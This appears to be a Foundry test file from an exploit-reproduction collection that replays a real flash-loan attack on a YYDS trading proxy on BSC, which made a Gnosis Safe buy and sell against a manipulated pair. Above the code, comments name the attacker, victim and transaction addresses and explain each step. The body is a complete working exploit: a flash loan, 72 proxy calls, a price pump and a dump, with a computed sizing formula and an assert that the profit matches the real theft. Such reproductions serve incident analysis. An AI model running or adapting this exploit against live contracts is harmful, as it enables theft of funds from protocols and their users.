// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~69.1K USDT (the attacker swapped it to 161.85 BNB)
// Attacker : https://bscscan.com/address/0xa0ccd7c80058ade6c1fa1a88c00493dc28ec201d
// Attack Contract : https://bscscan.com/address/0x3432895386431e883163764e93ea08eb948a1e27
// Vulnerable Contract : https://bscscan.com/address/0x812b8b239e551fbe987d02e6c7fcbc5e49894880
// Attack Tx : https://bscscan.com/tx/0xeef71d0eb5513e120ba11a70b7fd8a36cb567ce0af35e65994f4ab85f24701f1

// @Info
// Vulnerable Contract Code : not verified (ERC1967 proxy 0x812b8b23..., implementation 0x1f4671e52d5902e75953c8b05d48a8945cefcfb7)
// Victim : https://bscscan.com/address/0x5a1204f50857f4ce152a2e11401d68d30aeb7d14 (Gnosis Safe that funds the proxy)
// YYDS token : https://bscscan.com/address/0x9dafb5c77863f9d690460a0a8ee488c3a3645021#code
// YYDS/USDT pair : https://bscscan.com/address/0x727de295beb49d54520662d5d3c62f16818ca88b

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2132822151648657542
//
// The proxy is a public trading entry for YYDS. After the caller's swap on the YYDS/USDT pair it makes the opposite
// trade with the funds of a Gnosis Safe that has approved it, sized from the pair's current reserves:
//   buy  (selector 0x7ddbdfee): the Safe sells YYDS into the pair and takes 91.125% of the caller's USDT back out.
//   sell (selector 0x17961b24): the Safe pays USDT into the pair and buys YYDS back.
// In the attack transaction no reference-price check stopped these trades, and the proxy was called 72 times in a row.
//
// Attack steps (all in one transaction):
//   1. Flash borrow 500,000 USDT from Lista DAO Moolah.
//   2. Buy through the proxy 60 times, 5,000 USDT each. The Safe sells 33.85M YYDS into the pair at about 0.008 USDT.
//   3. Buy YYDS directly on PancakeSwap with 200,000 USDT, which pushes the pair price to about 1 USDT.
//   4. Sell through the proxy 12 times, each sized so the Safe spends a twelfth of its USDT. The Safe pays
//      334,963 USDT in total to buy back 0.37M YYDS, about 0.9 USDT each.
//   5. Sell the remaining YYDS into the pair and repay the flash loan.
// Result of the attack transaction: Safe -61,588 USDT and -33.48M YYDS, pair -7,533 USDT, attacker +69,121.66 USDT.
//
// Run with --evm-version cancun: the proxy call reverts under shanghai.
//
// The proxy implementation is not verified and its two selectors have no published signature, so they are called by
// selector with (amount, minOut, deadline). No amount is copied from the attack transaction: the 12 sell sizes are
// computed from the Safe's USDT balance and the pair's reserves (see _yydsToSellFor), and the profit still matches
// the attack transaction to the wei.

interface IYYDSToken {
    function balanceOf(
        address account
    ) external view returns (uint256);
    function approve(
        address spender,
        uint256 amount
    ) external returns (bool);
}

interface IYYDSMoolah {
    function flashLoan(
        address token,
        uint256 assets,
        bytes calldata data
    ) external;
}

interface IYYDSPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface IYYDSRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract YYDS_exp is BaseTestWithBalanceLog {
    uint256 blocknumToForkFrom = 139_464_518 - 1;

    IYYDSToken constant USDT = IYYDSToken(0x55d398326f99059fF775485246999027B3197955);
    IYYDSToken constant YYDS = IYYDSToken(0x9DAfb5c77863f9D690460a0A8ee488c3a3645021);
    IYYDSMoolah constant MOOLAH = IYYDSMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IYYDSRouter constant ROUTER = IYYDSRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IYYDSPair constant PAIR = IYYDSPair(0x727dE295bEb49d54520662d5D3c62f16818CA88B);
    address constant PROXY = 0x812b8b239e551fbe987d02E6c7fcBC5e49894880;
    address constant SAFE = 0x5A1204f50857f4Ce152A2E11401d68D30aEb7d14;

    bytes4 constant PROXY_BUY = 0x7ddbdfee; // (uint256 usdtIn, uint256 minOut, uint256 deadline)
    bytes4 constant PROXY_SELL = 0x17961b24; // (uint256 yydsIn, uint256 minOut, uint256 deadline)

    uint256 constant SELLS = 12;
    // On a sell the proxy makes the Safe pay 100,985 USDT into the pair for every 100,000 USDT the seller takes out.
    uint256 constant SAFE_PAYS_PER_100K = 100_985;

    function setUp() public {
        vm.createSelectFork("bsc", blocknumToForkFrom);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(YYDS), "YYDS");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(PROXY, "YYDS trading proxy");
        vm.label(SAFE, "Gnosis Safe (victim)");
    }

    function testExploit() public balanceLog {
        // The default test contract address already holds 26.54 USDT on BSC at this block, so profit is a difference.
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 safeUsdtBefore = USDT.balanceOf(SAFE);
        uint256 safeYydsBefore = YYDS.balanceOf(SAFE);

        USDT.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), 500_000 ether, "");

        uint256 profit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("Attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("Safe USDT lost", safeUsdtBefore - USDT.balanceOf(SAFE), 18);
        emit log_named_decimal_uint("Safe YYDS lost", safeYydsBefore - YYDS.balanceOf(SAFE), 18);
        // Same figure as the attack transaction, which swapped exactly this much USDT to BNB at the end.
        assertEq(profit, 69_121_664_448_118_285_291_177, "profit differs from the attack transaction");
        assertEq(YYDS.balanceOf(address(this)), 0, "YYDS left over");
    }

    function onMoolahFlashLoan(
        uint256,
        bytes calldata
    ) external {
        require(msg.sender == address(MOOLAH), "only Moolah");
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(PROXY, type(uint256).max);
        YYDS.approve(address(ROUTER), type(uint256).max);
        YYDS.approve(PROXY, type(uint256).max);

        // Step 2: 60 buys through the proxy.
        for (uint256 i = 0; i < 60; i++) {
            _callProxy(PROXY_BUY, 5000 ether);
        }

        // Step 3: direct buy on PancakeSwap pushes the YYDS price up.
        _swap(address(USDT), address(YYDS), 200_000 ether);

        // Step 4: 12 sells through the proxy, sized so that the Safe's USDT is spent in 12 equal parts.
        for (uint256 i = 0; i < SELLS; i++) {
            uint256 safePays = USDT.balanceOf(SAFE) / (SELLS - i);
            _callProxy(PROXY_SELL, _yydsToSellFor(safePays * 100_000 / SAFE_PAYS_PER_100K));
        }

        // Step 5: dump the rest. Moolah pulls the 500,000 USDT back after this callback returns.
        _swap(address(YYDS), address(USDT), YYDS.balanceOf(address(this)));
    }

    // YYDS to sell so that the pair pays about `usdtOut`: the PancakeSwap price with its 0.25% fee, grossed up for the
    // 3% the token keeps from a transfer into the pair.
    function _yydsToSellFor(
        uint256 usdtOut
    ) internal view returns (uint256) {
        (uint256 reserveUsdt, uint256 reserveYyds,) = PAIR.getReserves(); // token0 = USDT, token1 = YYDS
        uint256 amountIn = reserveYyds * usdtOut * 10_000 / ((reserveUsdt - usdtOut) * 9975);
        return amountIn * 100 / 97;
    }

    function _callProxy(
        bytes4 selector,
        uint256 amount
    ) internal {
        (bool ok,) = PROXY.call(abi.encodeWithSelector(selector, amount, uint256(1), block.timestamp));
        require(ok, "proxy call failed");
    }

    function _swap(
        address from,
        address to,
        uint256 amount
    ) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
